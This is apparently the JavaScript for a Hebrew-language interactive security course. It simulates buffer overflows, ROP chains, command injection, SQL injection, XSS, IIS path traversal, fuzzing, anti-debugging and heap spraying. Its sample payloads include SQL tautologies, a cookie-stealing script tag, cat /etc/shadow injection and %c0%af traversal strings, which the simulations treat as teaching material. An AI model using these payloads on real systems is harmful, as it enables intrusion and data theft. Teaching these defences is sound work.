statusBox.className = "mt-4 p-4 rounded-xl bg-emerald-950/40 border border-emerald-800 text-xs space-y-1.5 font-mono";
titleEl.textContent = "ביצוע תקין (Safe Execution)";
titleEl.className = "text-emerald-400 font-bold";
descEl.textContent = `הקלט בן ${len} הבתים נכנס במלואו לתוך החוצץ buf[8]. המחסנית לא נפגעה ופקודת ret חזרה בהצלחה ל-0x0804843b.`;
} else if (sim61_state.canaryActive) {
statusBox.className = "mt-4 p-4 rounded-xl bg-amber-950/60 border border-amber-700 text-xs space-y-1.5 font-mono";
titleEl.textContent = "🚨 מנגנון Stack Canary בלם את התהליך! (Stack Smashing Detected)";
titleEl.className = "text-amber-400 font-bold";
descEl.textContent = `הקלט גלש מעבר ל-8 בתים ושיבש את ערך הקנרית (0x41414141). המהדר ביצע בדיקת __stack_chk_fail לפני פקודת ret, זיהה את השינוי וחיסל את התהליך (Fail-Stop) לפני שהמעבד קפץ לכתובת החזרה!`;
} else if (len > 16 && sim61_state.depActive) {
statusBox.className = "mt-4 p-4 rounded-xl bg-indigo-950/60 border border-indigo-700 text-xs space-y-1.5 font-mono";
titleEl.textContent = "🛑 מנגנון DEP/NX בלם הרצת קוד! (Access Violation / SEGV)";
titleEl.className = "text-indigo-400 font-bold";
descEl.textContent = `כתובת החזרה נדרסה בהצלחה והמעבד קפץ לתוך ה-Shellcode במחסנית. אולם חומרת המעבד זיהתה שדף המחסנית חסר הרשאת ביצוע (Execute Disabled) וזרקה פסיקת חומרה מידית!`;
} else if (len > 16 && !sim61_state.depActive) {
statusBox.className = "mt-4 p-4 rounded-xl bg-rose-950/80 border border-rose-600 text-xs space-y-1.5 font-mono animate-pulse";
titleEl.textContent = "💀 השתלטות מלאה על התהליך! (Arbitrary Code Execution)";
titleEl.className = "text-rose-400 font-black text-sm";
descEl.textContent = `ללא קנרית וללא DEP: המעבד קפץ ישירות ל-Shellcode שהוזרק במחסנית. מכיוון שהתוכנית פעלה בהרשאות SetUID Root, התוקף קיבל מעטפת שורש (root shell) מלאה על השרת!`;
}
}
/* ==========================================================================
SIMULATION 6.2: ROP GADGET CHAINER ENGINE
========================================================================== */
let sim62_state = {
chain: [],
regs: { eax: 0, ebx: 0, ecx: 0, esp: 0xBFFFF700 },
execStep: 0
};
const sim62_gadgets = {
1: { name: "pop eax; ret;", opcodes: "58 c3", addr: "0x08048200", action: (s) => { s.regs.eax = 0x0B; } },
2: { name: "pop ebx; ret;", opcodes: "5b c3", addr: "0x08048250", action: (s) => { s.regs.ebx = 0xBFFFF8A0; } },
3: { name: "pop ecx; ret;", opcodes: "59 c3", addr: "0x08048280", action: (s) => { s.regs.ecx = 0x00000000; } },
4: { name: "int 0x80; (syscall)", opcodes: "cd 80", addr: "0x080482B0", action: (s) => { s.isSyscall = true; } }
};
function sim62_init() {
sim62_renderChain();
sim62_updateRegs();
}
function sim62_reset() {
sim62_state.chain = [];
sim62_state.regs = { eax: 0, ebx: 0, ecx: 0, esp: 0xBFFFF700 };
sim62_state.execStep = 0;
sim62_renderChain();
sim62_updateRegs();
document.getElementById('sim62-status-text').textContent = "שרשרת אופסה. בחרו גאדג'טים מהמאגר כדי לבנות שרשרת ROP.";
}
function sim62_addGadget(id) {
if (sim62_state.chain.length >= 6) return;
sim62_state.chain.push(sim62_gadgets[id]);
sim62_renderChain();
}
function sim62_renderChain() {
const container = document.getElementById('sim62-stack-chain');
if (!container) return;
container.innerHTML = '';
if (sim62_state.chain.length === 0) {
container.innerHTML = `<div class="p-3 rounded-lg bg-slate-900 border border-slate-800 text-slate-500 text-center">[המחסנית ריקה - לחצו על 'הוסף' לצד גאדג'טים למעלה]</div>`;
return;
}
sim62_state.chain.forEach((g, idx) => {
const isCurrent = idx === sim62_state.execStep;
const div = document.createElement('div');
div.className = `p-2 rounded-lg border flex items-center justify-between transition-all ${
isCurrent ? 'bg-indigo-950 border-indigo-400 text-white ring-2 ring-indigo-500/50' : 'bg-slate-900 border-slate-800 text-slate-300'
}`;
div.innerHTML = `
<div class="flex items-center gap-2">
<span class="w-5 h-5 rounded bg-slate-800 text-slate-400 flex items-center justify-center text-[10px]">${idx + 1}</span>
<span class="font-mono text-indigo-300">${g.addr}</span>
<span class="text-slate-400">-></span>
<strong class="font-mono text-slate-200">${g.name}</strong>
</div>
<span class="text-[10px] text-slate-500 font-mono">[${g.opcodes}]</span>
`;
container.appendChild(div);
});
}
function sim62_updateRegs() {
const toHex = (v) => '0x' + (v >>> 0).toString(16).toUpperCase().padStart(8, '0');
document.getElementById('sim62-reg-eax').textContent = toHex(sim62_state.regs.eax);
document.getElementById('sim62-reg-ebx').textContent = toHex(sim62_state.regs.ebx);
document.getElementById('sim62-reg-ecx').textContent = toHex(sim62_state.regs.ecx);
document.getElementById('sim62-reg-esp').textContent = toHex(sim62_state.regs.esp);
}
function sim62_stepRet() {
if (sim62_state.execStep >= sim62_state.chain.length) {
document.getElementById('sim62-status-text').textContent = "כל הגאדג'טים בשרשרת בוצעו!";
return;
}
const currentG = sim62_state.chain[sim62_state.execStep];
currentG.action(sim62_state);
sim62_state.regs.esp += 4;
sim62_state.execStep++;
sim62_renderChain();
sim62_updateRegs();
const statusText = document.getElementById('sim62-status-text');
if (currentG.name.includes('int 0x80')) {
if (sim62_state.regs.eax === 0x0B) {
statusText.innerHTML = `🎉 <strong class="text-emerald-400">הצלחה!</strong> בוצעה קריאת sys_execve(EAX=11) לפתיחת מעטפת Root! עקפתם את מנגנון ה-DEP לחלוטין באמצעות שרשור חוקי של פקודות ret!`;
} else {
statusText.innerHTML = `⚠️ בוצע int 0x80 אך ערך ה-EAX אינו תואם ל-execve. השרת החזיר שגיאת syscall.`;
}
} else {
statusText.innerHTML = `בוצע <strong>${currentG.name}</strong>. המעבד קידם את ה-ESP ב-4 בתים ושולף את הגאדג'ט הבא מהמחסנית.`;
}
}
/* ==========================================================================
SIMULATION 6.3: COMMAND INJECTION TERMINAL ENGINE
========================================================================== */
function sim63_init() {}
function sim63_reset() {
document.getElementById('sim63-input-val').value = "report.txt";
document.getElementById('sim63-parsed-cmd').textContent = "ls report.txt > output";
document.getElementById('sim63-term-output').textContent = "[הקש על 'הרץ פקודה' כדי לבצע את הפקודה במעטפת]";
document.getElementById('sim63-term-status').textContent = "IDLE";
document.getElementById('sim63-term-status').className = "text-emerald-400";
}
function sim63_setPayload(val) {
document.getElementById('sim63-input-val').value = val;
}
function sim63_execute() {
const raw = document.getElementById('sim63-input-val').value;
const filter = document.querySelector('input[name="sim63-filter"]:checked').value;
let filtered = raw;
let blocked = false;
if (filter === 'bad_chars') {
// Blacklist: replace / ; [ ] < > & \t with _
const bad = /[\/;\[\]<>&\\t]/g;
filtered = raw.replace(bad, '_');
} else if (filter === 'whitelist') {
// Regex Whitelist: only alphanumeric, dot, dash, underscore
const whitelistRegex = /^[a-zA-Z0-9._-]+$/;
if (!whitelistRegex.test(raw)) {
blocked = true;
}
}
const termStatus = document.getElementById('sim63-term-status');
const parsedCmd = document.getElementById('sim63-parsed-cmd');
const termOut = document.getElementById('sim63-term-output');
if (blocked) {
termStatus.textContent = "BLOCKED BY WHITELIST";
termStatus.className = "text-emerald-400 font-bold";
parsedCmd.textContent = "[REQUEST TERMINATED PRIOR TO SHELL]";
termOut.textContent = `🛑 שגיאת אבטחה: הקלט "${raw}" נדחה ע"י מסנן הרשימה הלבנה!\nהקלט מכיל תווים אסורים שאינם תואמים את התבנית ^[a-zA-Z0-9._-]+$.\nשום קריאת מערכת Shell לא הופעלה!`;
return;
}
parsedCmd.textContent = `ls ${filtered} > output`;
termStatus.textContent = "EXECUTED";
termStatus.className = "text-rose-400 font-bold";
// Simulate shell behavior
if (filtered.includes('cat etc/shadow') || filtered.includes('cat /etc/shadow')) {
termOut.innerHTML = `[ls execution finished]\n<span class="text-rose-400 font-bold">--- /etc/shadow (DUMPED VIA INJECTION) ---</span>\nroot:$6$v8hP2Q$1oP...:18900:0:99999:7:::\ndaemon:*:18885:0:99999:7:::\nwww-data:*:18885:0:99999:7:::\nuser:$6$zKl90M$7wE...:18900:0:99999:7:::\n\n<span class="text-amber-300">⚠️ קובץ הסיסמאות הודלף לידי התוקף בהצלחה!</span>`;
} else if (filtered.includes('\n id') || filtered.includes('id')) {
termOut.innerHTML = `[ls execution finished]\nuid=0(root) gid=0(root) groups=0(root)\n<span class="text-rose-400">⚠️ פקודת id רצה בהרשאות root מלאות!</span>`;
} else {
termOut.textContent = `report.txt\nsample_data.csv\noutput\n\n[הפקודה הושלמה בהצלחה ללא חריגות]`;
}
}
/* ==========================================================================
SIMULATION 6.4: SQL INJECTION PLAYGROUND ENGINE
========================================================================== */
function sim64_init() {
sim64_runQuery();
}
function sim64_reset() {
document.getElementById('sim64-input-param').value = "Alice";
sim64_runQuery();
}
function sim64_setParam(val) {
document.getElementById('sim64-input-param').value = val;
sim64_runQuery();
}
function sim64_runQuery() {
const param = document.getElementById('sim64-input-param').value;
const mode = document.querySelector('input[name="sim64-mode"]:checked').value;
const queryDisplay = document.getElementById('sim64-query-display');
const logicEval = document.getElementById('sim64-logic-eval');
const tableBody = document.getElementById('sim64-table-body');
const allUsers = [
{ id: 101, name: "Alice", role: "Developer", salary: "$9,500" },
{ id: 102, name: "Bob", role: "QA Engineer", salary: "$8,200" },
{ id: 123, name: "Charlie", role: "Security Architect", salary: "$14,000" },
{ id: 999, name: "Admin", role: "Chief Executive Officer", salary: "$45,000" }
];
if (mode === 'prepared') {
queryDisplay.innerHTML = `<span class="text-slate-400">// Prepared Statement עם פרמטר מקומפל:</span><br>cmd.CommandText = "SELECT * FROM Users WHERE name = ?";<br>cmd.Parameters.AddWithValue("@p1", "<span class="text-emerald-400">${param}</span>");`;
logicEval.innerHTML = `<span class="text-emerald-400 font-bold">✅ הפרדה הרמטית בין קוד לנתונים:</span> הקלט מטופל כערך מחרוזת מילולי טהור. מנוע ה-SQL מחפש עובד ששמו המדויק הוא "${param}".`;
const match = allUsers.filter(u => u.name === param);
sim64_renderRows(match);
} else {
// Dynamic string concatenation
queryDisplay.innerHTML = `SELECT * FROM Users WHERE name = '<span class="text-amber-400 font-bold">${param}</span>';`;
// Check for Tautology injection
const isTautology = param.includes("' or '1'='1") || param.includes("' OR '1'='1") || param.includes("' OR 2>1") || param.includes("'x' or '1'='1");
if (isTautology) {
logicEval.innerHTML = `<span class="text-rose-400 font-bold">⚠️ הזרקת טאוטולוגיה (WHERE 1=1)!</span> התנאי הלוגי מקבל ערך אמת גורף (TRUE) עבור כל רשומה בטבלה. כל הרשומות במסד נשלפות!`;
sim64_renderRows(allUsers);
} else {
logicEval.innerHTML = `תנאי ה-WHERE תואם רק למשתמשים ששמם '${param}'.`;
const match = allUsers.filter(u => u.name === param);
sim64_renderRows(match);
}
}
}
function sim64_renderRows(rows) {
const tbody = document.getElementById('sim64-table-body');
if (!tbody) return;
tbody.innerHTML = '';
if (rows.length === 0) {
tbody.innerHTML = `<tr><td colspan="4" class="p-4 text-center text-slate-500">[לא נמצאו רשומות במסד הנתונים]</td></tr>`;
return;
}
rows.forEach(r => {
const tr = document.createElement('tr');
tr.className = "border-b border-slate-800 hover:bg-slate-800/50 transition-all";
tr.innerHTML = `
<td class="p-2.5 border border-slate-800 text-slate-400">${r.id}</td>
<td class="p-2.5 border border-slate-800 text-slate-200 font-bold">${r.name}</td>
<td class="p-2.5 border border-slate-800 text-slate-300">${r.role}</td>
<td class="p-2.5 border border-slate-800 text-emerald-400 font-bold">${r.salary}</td>
`;
tbody.appendChild(tr);
});
}
/* ==========================================================================
SIMULATION 6.5: XSS & SOP VISUALIZER ENGINE
========================================================================== */
function sim65_init() {}
function sim65_reset() {
document.getElementById('sim65-input-payload').value = "<scr" + "ipt>steal(document.cookie)</scr" + "ipt>";
document.getElementById('sim65-rendered-content').innerHTML = "שלום, אורח!";
document.getElementById('sim65-c2-log').textContent = "[ממתין לתעבורת עוגיות גנובות...]";
document.getElementById('sim65-toggle-escape').checked = false;
}
function sim65_setVal(v) {
document.getElementById('sim65-input-payload').value = v;
}
function sim65_sendPayload() {
const raw = document.getElementById('sim65-input-payload').value;
const isEscape = document.getElementById('sim65-toggle-escape').checked;
const rendered = document.getElementById('sim65-rendered-content');
const c2Log = document.getElementById('sim65-c2-log');
if (isEscape) {
// Escaped: show as text entities
const safe = raw.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
rendered.innerHTML = `<span class="text-slate-700">שלום, ${safe}!</span>`;
c2Log.textContent = `[קידוד פלט מופעל: תגיות סקריפט לא הורצו]\n[לא התקבלו עוגיות בשרת התוקף]`;
} else {
// Not escaped
if (raw.toLowerCase().includes('script') || raw.includes('steal')) {
rendered.innerHTML = `<div class="p-2 bg-rose-50 border border-rose-200 rounded text-rose-800 text-xs font-mono font-bold animate-pulse">🚨 קוד JavaScript הוזרק והופעל בהקשר bank.corp.internal!</div>`;
const now = new Date().toLocaleTimeString();
c2Log.innerHTML = `<span class="text-rose-400 font-bold">[${now}] EXFILTRATION RECEIVED:</span>\nOrigin: https://bank.corp.internal\nStolen Cookie: <strong class="text-amber-300">SID=98721_SECRET</strong>\nAction: Hijacking bank session!`;
} else {
rendered.textContent = `שלום, ${raw}!`;
c2Log.textContent = `[קלט רגיל הוצג ללא סקריפטים]`;
}
}
}
/* ==========================================================================
SIMULATION 6.6: SECURE CODING LAB ENGINE
========================================================================== */
function sim66_init() {}
function sim66_switchSubTab(tab) {
const pIis = document.getElementById('sim66-subpane-iis');
const pMmo = document.getElementById('sim66-subpane-mmorpg');
const pFuzz = document.getElementById('sim66-subpane-fuzzer');
const bIis = document.getElementById('sim66-subbtn-iis');
const bMmo = document.getElementById('sim66-subbtn-mmorpg');
const bFuzz = document.getElementById('sim66-subbtn-fuzzer');
pIis.classList.add('hidden');
pMmo.classList.add('hidden');
pFuzz.classList.add('hidden');
bIis.className = "px-3 py-1 rounded-lg bg-slate-800 text-slate-300 text-xs font-bold transition-all";
bMmo.className = "px-3 py-1 rounded-lg bg-slate-800 text-slate-300 text-xs font-bold transition-all";
bFuzz.className = "px-3 py-1 rounded-lg bg-slate-800 text-slate-300 text-xs font-bold transition-all";
if (tab === 'iis') {
pIis.classList.remove('hidden');
bIis.className = "px-3 py-1 rounded-lg bg-emerald-600 text-white text-xs font-bold transition-all";
} else if (tab === 'mmorpg') {
pMmo.classList.remove('hidden');
bMmo.className = "px-3 py-1 rounded-lg bg-emerald-600 text-white text-xs font-bold transition-all";
} else {
pFuzz.classList.remove('hidden');
bFuzz.className = "px-3 py-1 rounded-lg bg-emerald-600 text-white text-xs font-bold transition-all";
}
}
function sim66_setIis(v) {
document.getElementById('sim66-iis-path').value = v;
}
function sim66_testIis() {
const path = document.getElementById('sim66-iis-path').value;
const order = document.querySelector('input[name="sim66-iis-order"]:checked').value;
const out = document.getElementById('sim66-iis-output');
if (order === 'flawed') {
// Flawed order: Filter check BEFORE Unicode decode
const checkedForSlashDot = path.includes('../') || path.includes('..\\');
if (checkedForSlashDot) {
out.innerHTML = `<span class="text-emerald-400 font-bold">נחסם:</span> הנתיב מכיל ../ רגיל ונבלם בשלב הסינון הראשוני.`;
} else if (path.includes('%c0%af') || path.includes('%252f')) {
// Decoded AFTER filter!
out.innerHTML = `💀 <strong class="text-rose-400">עקיפת אבטחה מוצלחת (באג IIS 2000)!</strong><br>שלב 1 (סינון): הנתיב "${path}" לא הכיל סלאש רגיל ואושר.<br>שלב 2 (פענוח Unicode): השרת תרגם את %c0%af לסלאש / ויצר את הנתיב ../../winnt/system32/cmd.exe!<br>התוקף השיג גישה ישירה למעטפת הפקודות של השרת!`;
} else {
out.innerHTML = `נתיב קובץ רגיל: אושר להצגה.`;
}
} else {
// Correct order: Canonicalize FIRST, then check
const decoded = path.replace(/%c0%af/gi, '/').replace(/%252f/gi, '/');
if (decoded.includes('../') || decoded.includes('..\\')) {
out.innerHTML = `🛡️ <strong class="text-emerald-400">נבלם בהצלחה בזכות קנוניקליזציה נכונה!</strong><br>השרת תרגם תחילה את כל הקידודים לנתיב אחיד: "${decoded}".<br>בדיקת הסינון זיהתה חריגת ספריית אב (..) וחסמה את הבקשה הרמטית!`;
} else {
out.innerHTML = `נתיב קובץ תקין אושר לאחר קנוניקליזציה.`;
}
}
}
function sim66_startTransfer(withDisconnect) {
const goldA = document.getElementById('sim66-gold-a');
const goldB = document.getElementById('sim66-gold-b');
const statusA = document.getElementById('sim66-status-a');
const statusB = document.getElementById('sim66-status-b');
const out = document.getElementById('sim66-mmorpg-output');
if (withDisconnect) {
goldA.textContent = "10,000";
goldB.textContent = "10,000";
statusA.textContent = "פעיל (נכשל ביטול)";
statusA.className = "text-[10px] px-2 py-0.5 rounded bg-rose-950 text-rose-300 font-bold";
statusB.textContent = "פעיל (התקבל)";
statusB.className = "text-[10px] px-2 py-0.5 rounded bg-rose-950 text-rose-300 font-bold";
out.innerHTML = `🚨 <strong class="text-rose-400">כשל סנכרון ושכפול פריטים (Race Condition / Disconnect Bug)!</strong><br>בשל ניתוק כבל הרשת, שרת היעד יצר חשבון עם 10,000 זהב, אך הודעת המחיקה לא הגיעה לשרת המוצא!<br>סה"כ זהב ברשות השחקן: <strong class="text-amber-400 font-bold">20,000 (הוכפל!)</strong>. תופעה זו פותחת שוק שחור של כסף וירטואלי והורסת את כלכלת המשחק!`;
} else {
goldA.textContent = "0";
goldB.textContent = "10,000";
statusA.textContent = "הועבר בהצלחה";
statusA.className = "text-[10px] px-2 py-0.5 rounded bg-slate-800 text-slate-400";
statusB.textContent = "פעיל";
statusB.className = "text-[10px] px-2 py-0.5 rounded bg-emerald-950 text-emerald-300";
out.textContent = "העברה הושלמה בטרנזקציה אטומית: 10,000 זהב נגרעו משרת א' ונוספו לשרת ב'. סה\"כ נשמר.";
}
}
let sim66_fuzzCount = 0;
let sim66_crashCount = 0;
function sim66_runFuzzRound() {
const log = document.getElementById('sim66-fuzz-log');
const totalEl = document.getElementById('sim66-fuzz-total');
const crashEl = document.getElementById('sim66-fuzz-crashes');
const anomEl = document.getElementById('sim66-fuzz-anom');
const edgeInputs = [
"A".repeat(5000), "-1", "0x7FFFFFFF", "%s%s%s%s%s%n",
"\x00\xFF\xFE", "NaN", "null", "DROP TABLE", "999999999999999999"
];
log.innerHTML = ''; for (let i = 0; i < 6; i++) {
sim66_fuzzCount += 8;
const p = edgeInputs[Math.floor(Math.random() * edgeInputs.length)];
const isCrash = p.length > 100 || p.includes('%n') || p === "-1";
if (isCrash) sim66_crashCount++;
const entry = document.createElement('div');
entry.className = isCrash ? "text-rose-400 font-bold" : "text-slate-400";
entry.textContent = `[#${sim66_fuzzCount}] Input: "${p.substring(0, 15)}..." -> ${isCrash ? 'CRASH (SIGSEGV / OOB)' : 'OK (Handled)'}`;
log.prepend(entry);
}
totalEl.textContent = sim66_fuzzCount;
crashEl.textContent = sim66_crashCount;
anomEl.textContent = Math.floor(sim66_crashCount * 0.4);
}
/* ==========================================================================
SIMULATION 6.7: ANTI-DEBUG & HEAP SPRAY ENGINE
========================================================================== */
let sim67_state = {
debuggerAttached: true,
memoryPatched: false,
sprayed: false
};
function sim67_init() {
sim67_buildHeapGrid();
}
function sim67_switchSub(tab) {
const pPeb = document.getElementById('sim67-subpane-peb');
const pExc = document.getElementById('sim67-subpane-exc');
const pHeap = document.getElementById('sim67-subpane-heap');
const bPeb = document.getElementById('sim67-subbtn-peb');
const bExc = document.getElementById('sim67-subbtn-exc');
const bHeap = document.getElementById('sim67-subbtn-heap');
pPeb.classList.add('hidden');
pExc.classList.add('hidden');
pHeap.classList.add('hidden');
bPeb.className = "px-3 py-1 rounded-lg bg-slate-800 text-slate-300 text-xs font-bold transition-all";
bExc.className = "px-3 py-1 rounded-lg bg-slate-800 text-slate-300 text-xs font-bold transition-all";
bHeap.className = "px-3 py-1 rounded-lg bg-slate-800 text-slate-300 text-xs font-bold transition-all";
if (tab === 'peb') {
pPeb.classList.remove('hidden');
bPeb.className = "px-3 py-1 rounded-lg bg-purple-600 text-white text-xs font-bold transition-all";
} else if (tab === 'exc') {
pExc.classList.remove('hidden');
bExc.className = "px-3 py-1 rounded-lg bg-purple-600 text-white text-xs font-bold transition-all";
} else {
pHeap.classList.remove('hidden');
bHeap.className = "px-3 py-1 rounded-lg bg-purple-600 text-white text-xs font-bold transition-all";
sim67_buildHeapGrid();
}
}
function sim67_toggleDebugger() {
sim67_state.debuggerAttached = !sim67_state.debuggerAttached;
const btn = document.getElementById('sim67-btn-dbg');
const flag = document.getElementById('sim67-peb-flag');
if (sim67_state.debuggerAttached) {
btn.textContent = "נתק דיבאגר (הפוך ל-0)";
flag.textContent = "1 (TRUE)";
flag.className = "px-2 py-0.5 rounded bg-rose-950 text-rose-300 font-bold";
} else {
btn.textContent = "חבר דיבאגר (הפוך ל-1)";
flag.textContent = "0 (FALSE)";
flag.className = "px-2 py-0.5 rounded bg-emerald-950 text-emerald-300 font-bold";
}
}
function sim67_patchMemory() {
sim67_state.memoryPatched = true;
const flag = document.getElementById('sim67-peb-flag');
flag.textContent = "0 (SPOOFED BY RE)";
flag.className = "px-2 py-0.5 rounded bg-purple-950 text-purple-300 font-bold";
document.getElementById('sim67-peb-output').innerHTML = `🛠️ <strong class="text-purple-300">החוקר ערך את הזיכרון!</strong> ערך הדגל בכתובת fs:[30h]+2 עודכן ידנית ל-0, כדי להטעות את התוכנית לחשוב שאין דיבאגר.`;
}
function sim67_runPebCheck() {
const isDbg = sim67_state.debuggerAttached && !sim67_state.memoryPatched;
const strat = document.querySelector('input[name="sim67-peb-strat"]:checked').value;
const out = document.getElementById('sim67-peb-output');
if (!isDbg) {
out.innerHTML = `✅ <strong class="text-emerald-400">הבדיקה עברה:</strong> התוכנית זיהתה BeingDebugged=0 וממשיכה בריצתה הלגיטימית ללא שום חשד.`;
} else if (strat === 'exit') {
out.innerHTML = `🛑 <strong class="text-amber-400">מתכנת פשוט (Exit):</strong> התוכנית קראה ל-exit(0).<br>תגובת החוקר: החוקר מאתר תוך 30 שניות את ה-cmp ומחליף את פקודת היציאה בפקודות NOP כדי לעקוף אותה!`;
} else {
out.innerHTML = `🎭 <strong class="text-purple-400">מתכנת מתוחכם (לוחמת הטעיה - Deception):</strong><br>התוכנית לא קורסת ולא יוצאת! במקום זאת היא מפעילה אלגוריתם חישוב שגוי בכוונה, משבשת מפתחות ומוליכה את החוקר למבוי סתום שיגזול ממנו ימי חקירה שלמים!`;
}
}
function sim67_testException(withDbg) {
const out = document.getElementById('sim67-exc-output');
if (!withDbg) {
out.innerHTML = `1. בוצעה חלוקה באפס (Divide by Zero).<br>2. מערכת ההפעלה העבירה שליטה ישירות ל-Application Exception Handler.<br>3. התוכנית המשיכה בריצה רגילה. סטטוס: <span class="text-emerald-400 font-bold">לא מנוטרת</span>.`;
} else {
out.innerHTML = `🚨 <strong class="text-purple-400">דיבאגר זיהה את החריגה ראשון!</strong><br>הדיבאגר חטף את ה-Crash והחוקר הורה להמשיך ע"י <span class="text-amber-300">ContinueDebugEvent()</span>.<br>התוכנית זיהתה שה-Handler המקורי שלה נעקף ולא נקרא ישירות מהקרנל, ומסיקה בוודאות מוחלטת שהיא רצה תחת חקירה!`;
}
}
function sim67_buildHeapGrid() {
const grid = document.getElementById('sim67-heap-grid');
if (!grid) return;
grid.innerHTML = '';
log.innerHTML = ''; for (let i = 0; i < 6; i++) {
const cell = document.createElement('div');
cell.id = `heap-cell-${i}`;
cell.className = "rounded-xs bg-slate-900 border border-slate-800 transition-all flex items-center justify-center text-[9px] font-mono text-slate-700";
cell.textContent = "0x0";
grid.appendChild(cell);
}
}
function sim67_sprayHeap() {
sim67_state.sprayed = true;
for (let i = 0; i < 45; i++) {
const cell = document.getElementById(`heap-cell-${i}`);
if (cell) {
cell.className = "rounded-xs bg-emerald-600 border border-emerald-400 text-white font-bold text-[9px] font-mono transition-all";
cell.textContent = "NOP";
}
}
// Shellcode in some blocks
for (let i = 45; i < 50; i++) {
const cell = document.getElementById(`heap-cell-${i}`);
if (cell) {
cell.className = "rounded-xs bg-rose-600 border border-rose-400 text-white font-black text-[9px] font-mono transition-all animate-pulse";
cell.textContent = "SHELL";
}
}
document.getElementById('sim67-heap-coverage').textContent = "כיסוי ערימה: 90% NOP Sleds!";
document.getElementById('sim67-heap-output').innerHTML = `💦 ה-Heap רוסס ב-50MB של מגלשות NOP (0x90909090) שבסופן Shellcode. הסיכוי לנחיתה מוצלחת עומד כעת על מעל 90%!`;
}
function sim67_blindJump() {
const out = document.getElementById('sim67-heap-output');
if (!sim67_state.sprayed) {
out.innerHTML = `💥 <span class="text-rose-400 font-bold">הקפיצה נכשלה (Crash):</span> ה-Heap עדיין ריק! קפיצה עיוורת נחתה בכתובת בלתי מוקצית וגרמה ל-Segmentation Fault.`;
return;
}
const targetIdx = Math.floor(Math.random() * 45);
const cell = document.getElementById(`heap-cell-${targetIdx}`);
if (cell) cell.classList.add('ring-4', 'ring-amber-300');
out.innerHTML = `🎯 <strong class="text-emerald-400 font-bold">נחיתה מוצלחת בבלוק #${targetIdx}!</strong> המעבד נחת על מגלשת ה-NOP, החליק ישירות לתוך ה-Shellcode והריץ את הקוד הזדוני ללא צורך בידיעת הכתובת המדויקת!`;
}
// Initial bootstrap on DOM ready
document.addEventListener('DOMContentLoaded', () => {
let savedTab = 'tab-bof';
try {
const stored = localStorage.getItem('ch6_active_tab');
if (stored && TABS.includes(stored)) {
savedTab = stored;
}
} catch(e) {}
showTab(savedTab);
try { const savedMode = localStorage.getItem('ch6_study_mode'); if (['deep', 'basic', 'fast'].includes(savedMode)) { setStudyMode(savedMode, true); } } catch(e) {}
try {
const isCol = localStorage.getItem('ch6_sidebar_collapsed');
if (window.innerWidth < 768) {
document.body.classList.add('sidebar-collapsed');
} else
if (isCol === 'true') {
document.body.classList.add('sidebar-collapsed');
}
} catch(e) {}
});
/* ==========================================================================
ADDITIONAL MINI-SIMULATION CONTROLLERS
========================================================================== */
function mini21_jump(offset) {
const b0 = document.getElementById('mini21-btn-0');
const b2 = document.getElementById('mini21-btn-2');
const b3 = document.getElementById('mini21-btn-3');
[b0, b2, b3].forEach(b => {
if (b) b.className = "mini-btn bg-white text-teal-900 border-teal-300 hover:bg-teal-50";
});
const bytesBox = document.getElementById('mini21-bytes');
const res = document.getElementById('mini21-result');
if (!bytesBox || !res) return;
const rawBytes = [
{ hex: 'b8', desc: 'mov eax, ...' },
{ hex: '00', desc: 'imm32 byte 1' },
{ hex: '59', desc: 'pop ecx (0x59)' },
{ hex: 'c3', desc: 'ret (0xc3)' },
{ hex: '00', desc: 'imm32 byte 4' }
];
bytesBox.innerHTML = rawBytes.map((item, idx) => {
const active = (offset === 0) || (offset === 2 && (idx === 2 || idx === 3)) || (offset === 3 && idx === 3);
const cls = active
? (offset === 0 ? 'bg-teal-100 border-2 border-teal-600 text-teal-950 font-black scale-105' : 'bg-emerald-100 border-2 border-emerald-600 text-emerald-950 font-black scale-105')
: 'bg-white border border-slate-200 text-slate-400 opacity-60';
return `<div class="p-3 rounded-xl transition-all ${cls}">
<div class="text-sm font-mono font-black">0x${item.hex}</div>
<div class="text-[10px] font-sans mt-1">${item.desc}</div>
</div>`;
}).join('');
if (offset === 0) {
if (b0) b0.className = "mini-btn bg-teal-600 text-white";
res.innerHTML = '📌 <strong>קפיצה לתחילת הפקודה החוקית (<code>0x08048100</code>):</strong> המעבד מפרש את כל 5 הבתים <code>b8 00 59 c3 00</code> כפקודה אחת תמימה שכתב המתכנת: <code>mov eax, 0x00c35900</code>.';
} else if (offset === 2) {
if (b2) b2.className = "mini-btn bg-emerald-600 text-white";
res.innerHTML = '🎯 <strong>קפיצה לאמצע הפקודה! (<code>0x08048102</code> – המחרוזת הבינארית <code>"59c3"</code>):</strong> המעבד מדלג על שני הבתים הראשונים ומפענח את הבית <code>59</code> בתור <strong><code>pop ecx</code></strong> ואת הבית <code>c3</code> בתור <strong><code>ret</code></strong>! כך השגנו גאדג\'ט מושלם מאמצע פקודה חוקית!';
} else {
if (b3) b3.className = "mini-btn bg-amber-600 text-white";
res.innerHTML = '🔄 <strong>קפיצה לבית ה-<code>c3</code> בלבד (<code>0x08048103</code>):</strong> המעבד מבצע מיד פקודת <code>ret</code> (גאדג\'ט סרק לדילוג במחסנית).';
}
}
function mini51_mode(mode) {
const bExt = document.getElementById('mini51-btn-ext');
const bS = document.getElementById('mini51-btn-stored');
const bR = document.getElementById('mini51-btn-ref');
[bExt, bS, bR].forEach(b => {
if (b) b.className = "mini-btn bg-white text-sky-900 border-sky-300 hover:bg-sky-50";
});
const diag = document.getElementById('mini51-cards');
if (!diag) return;
if (mode === 'external') {
if (bExt) bExt.className = "mini-btn bg-sky-600 text-white";
diag.innerHTML = `
<div class="p-3.5 rounded-xl bg-slate-50 border border-slate-200">
<strong class="text-slate-900 block mb-1">1. סקריפט בדף של evil.com</strong>
סקריפט שרץ באתר החיצוני <code>evil.com</code> מנסה לגשת אל ה-<code>cookie</code> של המשתמש באתר <code>example.com</code>.
</div>
<div class="p-3.5 rounded-xl bg-emerald-50 border border-emerald-200">
<strong class="text-emerald-900 block mb-1">2. בדיקת Same Origin Policy</strong>
הדפדפן משווה את מקור הסקריפט (<code>evil.com</code>) למקור האובייקט (<code>example.com</code>) ומזהה שהם מאתרים שונים!
</div>
<div class="p-3.5 rounded-xl bg-emerald-100 border-2 border-emerald-400">
<strong class="text-emerald-950 block mb-1">3. חסימה מלאה בדפדפן ✅</strong>
מדיניות <code>same origin</code> מאפשרת לסקריפט גישה רק לאובייקטים הנמצאים באותו אתר שבו רץ הסקריפט – והגישה נחסמת!
</div>
`;
} else if (mode === 'stored') {
if (bS) bS.className = "mini-btn bg-emerald-600 text-white";
